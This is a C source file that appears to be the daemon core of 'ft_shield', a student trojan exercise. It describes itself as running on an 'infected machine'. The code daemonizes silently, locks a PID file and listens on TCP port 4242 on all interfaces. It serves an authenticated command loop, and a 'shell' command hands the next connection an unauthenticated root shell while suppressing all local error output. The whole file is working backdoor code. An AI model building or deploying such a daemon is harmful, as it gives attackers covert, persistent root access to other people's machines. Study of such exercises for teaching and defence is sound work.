/*
** ==========================================================================
** ft_shield_daemon.c - Core daemon process
** ==========================================================================
**
** This module contains the daemon lifecycle:
**
**  1. Daemonize — double-fork to background, detach from terminal.
**  2. Single-instance — PID file with fcntl lock.
**  3. Shared memory — mmap for inter-process communication.
**  4. Socket — TCP listener on port 4242.
**  5. Accept loop — fork per client, with shell_ready flag support.
**
** SUBJECT REQUIREMENTS ADDRESSED:
**  - "This program will be launched as a background process like a daemon."
**  - "You should be able to launch only one daemon instance."
**  - "The daemon will have to plug into 4242 port."
**  - "It has to offer a 3 clients connection simultaneously."
**  - "No error message must appear on the targeted machine."
*/

#include "ft_shield.h"

/* g_daemon is defined in ft_shield_utils.c (single definition rule) */

/* ======================================================================= */
/*  ft_shield_daemonize                                                     */
/* ======================================================================= */
/*
** Standard UNIX daemonization — the "double-fork" technique:
**
** FIRST FORK:
**   Parent exits → child is orphaned and adopted by init/systemd.
**   This detaches us from the calling shell.
**
** setsid():
**   Create a new session and process group.
**   We become the session leader with no controlling terminal.
**
** SECOND FORK:
**   The session leader could re-acquire a terminal by opening a tty.
**   By forking again and having the session leader exit, the final
**   child can NEVER acquire a controlling terminal.
**
** chdir("/"):
**   Required by subject (uses chdir).
**   Prevents holding any filesystem mount busy.
**
** File descriptor cleanup:
**   Close stdin/stdout/stderr and redirect to /dev/null.
**   The daemon must not write to any terminal.
*/
int	ft_shield_daemonize(void)
{
	pid_t	pid;
	int		devnull;

	/* First fork — detach from parent shell */
	pid = fork();
	if (pid < 0)
		return (-1);
	if (pid > 0)
		_exit(0);  /* Parent exits immediately */

	/* Create new session — become session leader */
	if (setsid() < 0)
		return (-1);

	/* Second fork — prevent terminal re-acquisition */
	pid = fork();
	if (pid < 0)
		return (-1);
	if (pid > 0)
		_exit(0);  /* Session leader exits */

	/*
	** We are now the final daemon process:
	** - Not a session leader (can't acquire terminal)
	** - No controlling terminal
	** - Adopted by init/systemd
	*/

	/* Change to root directory (subject requires chdir) */
	if (chdir("/") < 0)
		return (-1);

	/* Set file creation mask to allow proper permissions */
	umask(0);

	/* Close and redirect standard file descriptors to /dev/null */
	close(STDIN_FILENO);
	close(STDOUT_FILENO);
	close(STDERR_FILENO);

	devnull = open("/dev/null", O_RDWR);
	if (devnull < 0)
		return (-1);

	/* dup2: duplicate devnull fd to stdin, stdout, stderr */
	dup2(devnull, STDIN_FILENO);
	dup2(devnull, STDOUT_FILENO);
	dup2(devnull, STDERR_FILENO);

	if (devnull > 2)
		close(devnull);

	return (0);
}

/* ======================================================================= */
/*  ft_shield_check_single_instance                                         */
/* ======================================================================= */
/*
** Ensures only ONE daemon instance runs at a time.
**
** MECHANISM:
**   1. Open PID_FILE (/var/run/ft_shield.pid).
**   2. Try to acquire an exclusive write-lock via fcntl(F_SETLK).
**   3. If lock fails → another instance is running → return -1.
**   4. If lock succeeds → write our PID → keep fd open (lock persists).
**
** The lock is automatically released when the process exits (even on crash).
** This is more robust than checking if a PID file exists.
*/
int	ft_shield_check_single_instance(void)
{
	int				fd;
	struct flock	fl;
	char			pid_str[32];
	int				len;

	/* Open or create the PID file */
	fd = open(PID_FILE, O_CREAT | O_RDWR, 0644);
	if (fd < 0)
		return (-1);

	/*
	** Set up an exclusive write lock on the entire file.
	** F_SETLK is non-blocking: if the lock is held, it fails immediately.
	**
	** struct flock fields:
	**   l_type   = F_WRLCK   — exclusive (write) lock
	**   l_whence = SEEK_SET  — lock from start of file
	**   l_start  = 0         — offset 0
	**   l_len    = 0         — lock entire file
	*/
	memset(&fl, 0, sizeof(fl));
	fl.l_type = F_WRLCK;
	fl.l_whence = SEEK_SET;
	fl.l_start = 0;
	fl.l_len = 0;

	if (fcntl(fd, F_SETLK, &fl) < 0)
	{
		/* Lock failed — another instance is running */
		close(fd);
		return (-1);
	}

	/* Lock acquired — write our PID */
	if (ftruncate(fd, 0) < 0)
	{
		close(fd);
		return (-1);
	}

	/* Convert PID to string manually (avoid snprintf / stdio dependency) */
	{
		pid_t	p;
		int		i;

		p = getpid();
		i = 0;
		/* Write digits in reverse, then swap */
		if (p == 0)
			pid_str[i++] = '0';
		else
		{
			while (p > 0)
			{
				pid_str[i++] = '0' + (p % 10);
				p /= 10;
			}
		}
		/* Reverse the digits */
		{
			int	a;
			int	b;
			char	tmp;

			a = 0;
			b = i - 1;
			while (a < b)
			{
				tmp = pid_str[a];
				pid_str[a] = pid_str[b];
				pid_str[b] = tmp;
				a++;
				b--;
			}
		}
		pid_str[i++] = '\n';
		len = i;
	}
	if (write(fd, pid_str, len) < 0)
	{
		close(fd);
		return (-1);
	}

	/*
	** IMPORTANT: do NOT close fd.
	** The fcntl lock is tied to the file descriptor.
	** Closing it would release the lock.
	** We store the fd in g_daemon.pid_fd and keep it open.
	*/
	return (fd);
}

/* ======================================================================= */
/*  ft_shield_init_shared                                                   */
/* ======================================================================= */
/*
** Allocate shared memory for communication between parent and children.
**
** mmap(MAP_SHARED | MAP_ANONYMOUS):
**   MAP_SHARED    — modifications are visible to all processes that
**                   share the mapping (parent + forked children).
**   MAP_ANONYMOUS — not backed by a file; memory is zero-initialized.
**
** This gives us:
**   shared->shell_ready    = 0 (no shell pending)
**   shared->active_clients = 0 (no clients connected)
*/
int	ft_shield_init_shared(void)
{
	g_daemon.shared = mmap(
			NULL,
			sizeof(t_shared_state),
			PROT_READ | PROT_WRITE,
			MAP_SHARED | MAP_ANONYMOUS,
			-1,
			0
			);

	if (g_daemon.shared == MAP_FAILED)
	{
		g_daemon.shared = NULL;
		return (-1);
	}

	/* Explicitly zero (mmap already zeroes, but be explicit) */
	g_daemon.shared->shell_ready = 0;
	g_daemon.shared->active_clients = 0;

	return (0);
}

/* ======================================================================= */
/*  ft_shield_create_socket                                                 */
/* ======================================================================= */
/*
** Create, configure, bind, and listen on a TCP socket at port 4242.
**
** socket(AF_INET, SOCK_STREAM, 0):
**   AF_INET     — IPv4
**   SOCK_STREAM — TCP (reliable, connection-oriented)
**
** setsockopt(SO_REUSEADDR):
**   Allows immediate rebind after daemon restart.
**   Without this, bind() would fail with "Address already in use"
**   for ~60 seconds after the previous daemon exits.
**
** bind(INADDR_ANY, 4242):
**   Listen on ALL network interfaces at port 4242.
**
** listen(fd, 5):
**   Backlog of 5 pending connections in the kernel queue.
*/
int	ft_shield_create_socket(void)
{
	struct sockaddr_in	addr;
	int					fd;
	int					reuse;

	/* Create TCP socket */
	fd = socket(AF_INET, SOCK_STREAM, 0);
	if (fd < 0)
		return (-1);

	/* Allow port reuse for quick restarts */
	reuse = 1;
	if (setsockopt(fd, SOL_SOCKET, SO_REUSEADDR, &reuse, sizeof(reuse)) < 0)
	{
		close(fd);
		return (-1);
	}

	/* Bind to 0.0.0.0:4242 */
	memset(&addr, 0, sizeof(addr));
	addr.sin_family = AF_INET;
	addr.sin_addr.s_addr = htonl(INADDR_ANY);
	addr.sin_port = htons(SHIELD_PORT);

	if (bind(fd, (struct sockaddr *)&addr, sizeof(addr)) < 0)
	{
		close(fd);
		return (-1);
	}

	/* Start listening with backlog of 5 */
	if (listen(fd, 5) < 0)
	{
		close(fd);
		return (-1);
	}

	return (fd);
}

/* ======================================================================= */
/*  ft_shield_handle_client (static helper)                                 */
/* ======================================================================= */
/*
** Called in the CHILD process after fork.
**
** If shared->shell_ready is set, this connection gets a direct root shell
** (spawned by a previous client's "shell" command).
**
** Otherwise, the client must authenticate and enters the $> command loop.
*/
static void	ft_shield_handle_client(int client_fd)
{
	if (g_daemon.shared->shell_ready)
	{
		/*
		** Shell mode: the previous client typed "shell" in the
		** command interface.  This connection bypasses authentication
		** and gets a direct root shell.
		** Reset the flag so subsequent connections require auth again.
		*/
		g_daemon.shared->shell_ready = 0;
		ft_shield_root_shell(client_fd);
	}
	else
	{
		/*
		** Normal mode: authenticate the client.
		** On success, enter the $> command interface.
		** On failure, the connection is simply closed (no error msg).
		*/
		if (ft_shield_authenticate(client_fd))
			ft_shield_command_loop(client_fd);
	}
}

/* ======================================================================= */
/*  ft_shield_daemon_start                                                  */
/* ======================================================================= */
/*
** Main daemon entry point — called when binary is at /bin/ft_shield.
**
** LIFECYCLE:
**   1. Daemonize (double-fork, setsid, chdir /, close fds)
**   2. PID lock (single instance enforcement)
**   3. Signal handlers (SIGTERM, SIGCHLD, SIGPIPE)
**   4. Shared memory init (shell_ready, active_clients)
**   5. Socket creation (port 4242)
**   6. Accept loop:
**      - Reap zombies (waitpid WNOHANG)
**      - Accept connection
**      - Reject if >= MAX_CLIENTS (error msg to CLIENT only)
**      - Fork child → handle_client
**
** SUBJECT QUOTE:
**   "No error message must appear during the creation or the use
**    of the binary on the targeted machine!!!!!!"
*/
void	ft_shield_daemon_start(void)
{
	int					client_fd;
	struct sockaddr_in	client_addr;
	socklen_t			client_len;
	pid_t				child;

	/* Step 1: Become a proper daemon */
	if (ft_shield_daemonize() < 0)
		_exit(1);

	/* Step 2: Ensure we're the only instance */
	g_daemon.pid_fd = ft_shield_check_single_instance();
	if (g_daemon.pid_fd < 0)
		_exit(0);  /* Another instance running — exit silently */

	/* Step 3: Install signal handlers */
	if (ft_shield_setup_signals() < 0)
		_exit(1);

	/* Step 4: Initialize shared memory for parent-child communication */
	if (ft_shield_init_shared() < 0)
		_exit(1);

	/* Step 5: Create listening socket on port 4242 */
	g_daemon.listen_socket = ft_shield_create_socket();
	if (g_daemon.listen_socket < 0)
		_exit(1);

	g_daemon.is_running = 1;
	g_daemon.daemon_pid = getpid();

	/* Step 6: Main accept loop */
	while (g_daemon.is_running)
	{
		/*
		** Reap any terminated child processes.
		** waitpid(-1, ..., WNOHANG) returns immediately if no children
		** have exited.  Each reaped child decrements the client count.
		** This prevents zombie process accumulation.
		*/
		while (waitpid(-1, NULL, WNOHANG) > 0)
		{
			if (g_daemon.shared->active_clients > 0)
				g_daemon.shared->active_clients--;
		}

		/* Accept a new client connection (blocking call) */
		client_len = sizeof(client_addr);
		client_fd = accept(g_daemon.listen_socket,
				(struct sockaddr *)&client_addr, &client_len);

		if (client_fd < 0)
		{
			/*
			** accept() was likely interrupted by SIGCHLD — this is
			** expected behavior so we can reap zombies above.
			** Just continue the loop.
			*/
			if (errno == EINTR)
				continue ;
			continue ;
		}

		/*
		** Check client limit (subject requires max 3).
		** Error message goes to CLIENT only — NOT to the infected machine.
		*/
		if (g_daemon.shared->active_clients >= MAX_CLIENTS)
		{
			ft_shield_send(client_fd,
				"ft_shield: Maximum clients reached.\n", 36);
			close(client_fd);
			continue ;
		}

		/* Fork a child process to handle this client */
		child = fork();
		if (child < 0)
		{
			/* fork failed — close client, continue */
			close(client_fd);
			continue ;
		}

		if (child == 0)
		{
			/*
			** CHILD PROCESS:
			** Close the listening socket (only parent needs it).
			** Handle the client (auth + command loop, or root shell).
			** Then close the client socket and exit.
			*/
			close(g_daemon.listen_socket);
			ft_shield_handle_client(client_fd);
			close(client_fd);
			_exit(0);
		}

		/*
		** PARENT PROCESS:
		** Close the client socket (only child needs it).
		** Increment active client count.
		*/
		g_daemon.shared->active_clients++;
		close(client_fd);
	}

	/* Daemon shutting down — clean up all resources */
	ft_shield_cleanup();
	_exit(0);
}
